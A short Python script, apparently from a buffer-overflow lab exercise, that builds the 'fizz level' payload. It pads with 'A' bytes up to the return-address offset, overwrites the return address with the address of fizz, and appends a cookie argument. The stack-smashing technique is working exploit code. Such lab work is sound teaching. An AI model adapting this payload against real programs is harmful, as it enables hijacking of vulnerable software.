#!/usr/bin/env python3
"""Build the cookie-argument payload for the fizz level."""

from __future__ import annotations

import argparse
import pathlib
import sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / "tools"))

from payload_common import FIZZ, OFFSET_TO_RETURN, DEFAULT_COOKIE, little_endian, parse_integer, write_hex


parser = argparse.ArgumentParser()
parser.add_argument("--cookie", type=parse_integer, default=DEFAULT_COOKIE)
parser.add_argument("--output", type=pathlib.Path, default=pathlib.Path("build/t02-fizz.hex"))
args = parser.parse_args()

payload = b"A" * OFFSET_TO_RETURN
payload += little_endian(FIZZ)
payload += little_endian(0)
payload += little_endian(args.cookie)
write_hex(args.output, payload)
